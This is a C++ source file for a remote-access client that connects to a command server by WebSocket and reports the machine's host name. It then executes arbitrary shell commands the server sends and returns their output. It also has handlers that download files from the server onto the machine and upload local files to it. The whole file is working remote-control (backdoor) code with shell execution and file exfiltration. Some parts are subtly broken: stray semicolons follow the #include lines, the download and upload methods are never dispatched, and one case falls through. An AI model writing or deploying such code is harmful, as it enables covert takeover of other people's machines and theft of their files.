#define XID "mostafacomputer"
#define SERVER_URL "http://127.0.0.1:6000"
#define WS_URL "ws://127.0.0.1:5003"

#include "third_party/libuv/include/uv.h";
#include "third_party/cpp-httplib/httplib.h";
#include "third_party/ixwebsocket/ixwebsocket/IXWebSocket.h";
#include "third_party/nlohmann-json/single_include/nlohmann/json.hpp";

#include <cstdio>;
#include <array>;
#include <string>;
#include <iostream>;
#include <thread>;
#include <chrono>;
#include <fstream>;

#ifdef _WIN32
    #include <windows.h>
#else
    #include <unistd.h>
    #include <limits.h>
#endif

using json = nlohmann::json;

std::string getHostName() {
#ifdef _WIN32
    char buffer[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buffer);
    if (GetComputerNameA(buffer, &size)) {
        return std::string(buffer);
    }
    return "Unknown";
#else
    char buffer[HOST_NAME_MAX + 1];
    if (gethostname(buffer, sizeof(buffer)) == 0) {
        return std::string(buffer);
    }
    return "Unknown";
#endif
}

std::string exec(const std::string& cmd) {
    std::array<char, 4096> buffer;
    std::string result;
    FILE* pipe = popen(cmd.c_str(), "r");
    if (!pipe) {
        return "popen failed";
    }
    while (fgets(buffer.data(), buffer.size(), pipe) != nullptr) {
        result += buffer.data();
    }
    int status = pclose(pipe);
    return result;
}

class XBlueUtils {
    public:
        ix::WebSocket wsclient;

        XBlueUtils(){
            onMessage();
            connect();
        }

        void onMessage();
        void connect();
        bool isOpen();
        int sendMessage(json& jdata);
};

enum class XMethod { shell, forceDownload, forceUpload, unknown };

XMethod toMethod(const std::string& method){
    if (method == "shell"){
        return XMethod::shell;
    } else {
        return XMethod::unknown;
    }
};

void XBlueUtils::onMessage(){
    wsclient.setOnMessageCallback([this](const ix::WebSocketMessagePtr& msg) {
        switch (msg->type){
            case ix::WebSocketMessageType::Open:
                std::cout << "connected";
                {
                    std::string hostname = getHostName();
                    json j = {{"device_name", hostname}, {"method", "connect"}};
                    sendMessage(j);
                }
                break;
            case ix::WebSocketMessageType::Close:
                std::cout << "closed";
                break;
            case ix::WebSocketMessageType::Error:
                std::cout << "error:" << msg->errorInfo.reason << "\n";
                break;
            case ix::WebSocketMessageType::Message:
                try {
                    json message = json::parse(msg->str);
                    XMethod method = toMethod(message.value<std::string>("method", ""));
                    switch (method){
                        case XMethod::shell: {
                            json obj = {};
                            obj["to_id"] = message.value<std::string>("id", "");
                            obj["method"] = "shell";
                            try {
                                std::string cmd = message.value<std::string>("cmd", "");
                                std::string output = exec(cmd);
                                obj["status"] = true;
                                obj["output"] = output;
                                obj["cmd"] = cmd;
                            } catch (const std::exception &e){
                                obj["status"] = false;
                                obj["message"] = e.what();
                            }
                                sendMessage(obj);
                            break;
                        }
                        case XMethod::forceDownload: {
                            std::string dlurl = message.value<std::string>("endpoint", "");
                            std::string filepath = message.value<std::string>("filepath", "x.txt");
                            if (dlurl.length() == 0){
                                return;
                            } else {
                                httplib::Client cli(SERVER_URL);
                                std::ofstream ofs(filepath, std::ios::binary);
                                if (!ofs){
                                    std::cerr << "cannot open file for writing" << "\n";
                                    return;
                                }

                                auto res = cli.Get(
                                    dlurl,
                                    [&](const char* data, size_t data_length) {
                                        ofs.write(data, data_length);
                                        return static_cast<bool>(ofs);
                                    }
                                );
                                
                                json j = {};
                                j["to_id"] = message.value<std::string>("id", "");
                                j["method"] = "forceDownload";

                                if (res && res->status == 200){
                                    j["status"] = true;
                                    j["filepath"] = filepath;
                                } else {
                                    j["status"] = false;
                                    j["message"] = "cannot reach result";
                                }

                                sendMessage(j);
                            }
                            break;
                        }
                        case XMethod::forceUpload: {
                            std::string to_id = message.value<std::string>("to_id", "");
                            std::string filename = message.value<std::string>("filename", "x.txt");
                            std::string filepath = message.value<std::string>("filepath", "C:\\");
                            std::string mimetype = message.value<std::string>("mimetype", "application/octet-stream");
                            httplib::Client cli(SERVER_URL);

                            httplib::UploadFormDataItems items = {
                                {"id", XID, "", ""},
                                {"to_id", to_id, "", ""}
                            };

                            httplib::FormDataProviderItems providers = {
                                httplib::make_file_provider(filename, filepath, filename, mimetype)
                            };

                            auto res = cli.Post("/upload", httplib::Headers{}, items, providers);
                            json j = {};
                            j["method"] = "forceUpload";
                            j["to_id"] = to_id;
                            if (res && res->status == 200){
                                j["status"] = true;
                                j["filename"] = filename;
                                j["filepath"] = filepath;
                                j["mimetype"] = mimetype;
                            } else {
                                j["status"] = false;
                                j["message"] = "cannot upload the file";
                            }
                        }
                        default:
                            break;
                    }
                } catch (const json::parse_error &e){
                    std::cerr << e.what() << "\n";
                }
                break;
            default:
                break;
        }
    });
}

void XBlueUtils::connect(){
    wsclient.setUrl(WS_URL);
    wsclient.start();
}

bool XBlueUtils::isOpen(){
    return wsclient.getReadyState() == ix::ReadyState::Open;
}

int XBlueUtils::sendMessage(json& jdata){
    bool isConnected = isOpen();
    if (!isConnected){
        return 1;
    }

    jdata.emplace("id", XID);
    
    std::string body = jdata.dump();
    httplib::Client cli(SERVER_URL);

    auto res = cli.Post("/sendMessage", body, "application/json");
    return 0;
}

int main(){
    XBlueUtils xutils{};
    std::this_thread::sleep_for(
        std::chrono::seconds(10)
    );

    uv_loop_t* loop = uv_default_loop();

    uv_timer_t timer;
    uv_timer_init(loop, &timer);
    timer.data = &xutils;
    uv_timer_start(&timer, [](uv_timer_t* handle) {
        auto* self = static_cast<XBlueUtils*>(handle->data);
        if (!self->isOpen()) self->connect();
    }, 2000, 2000);

    uv_run(loop, UV_RUN_DEFAULT);
}
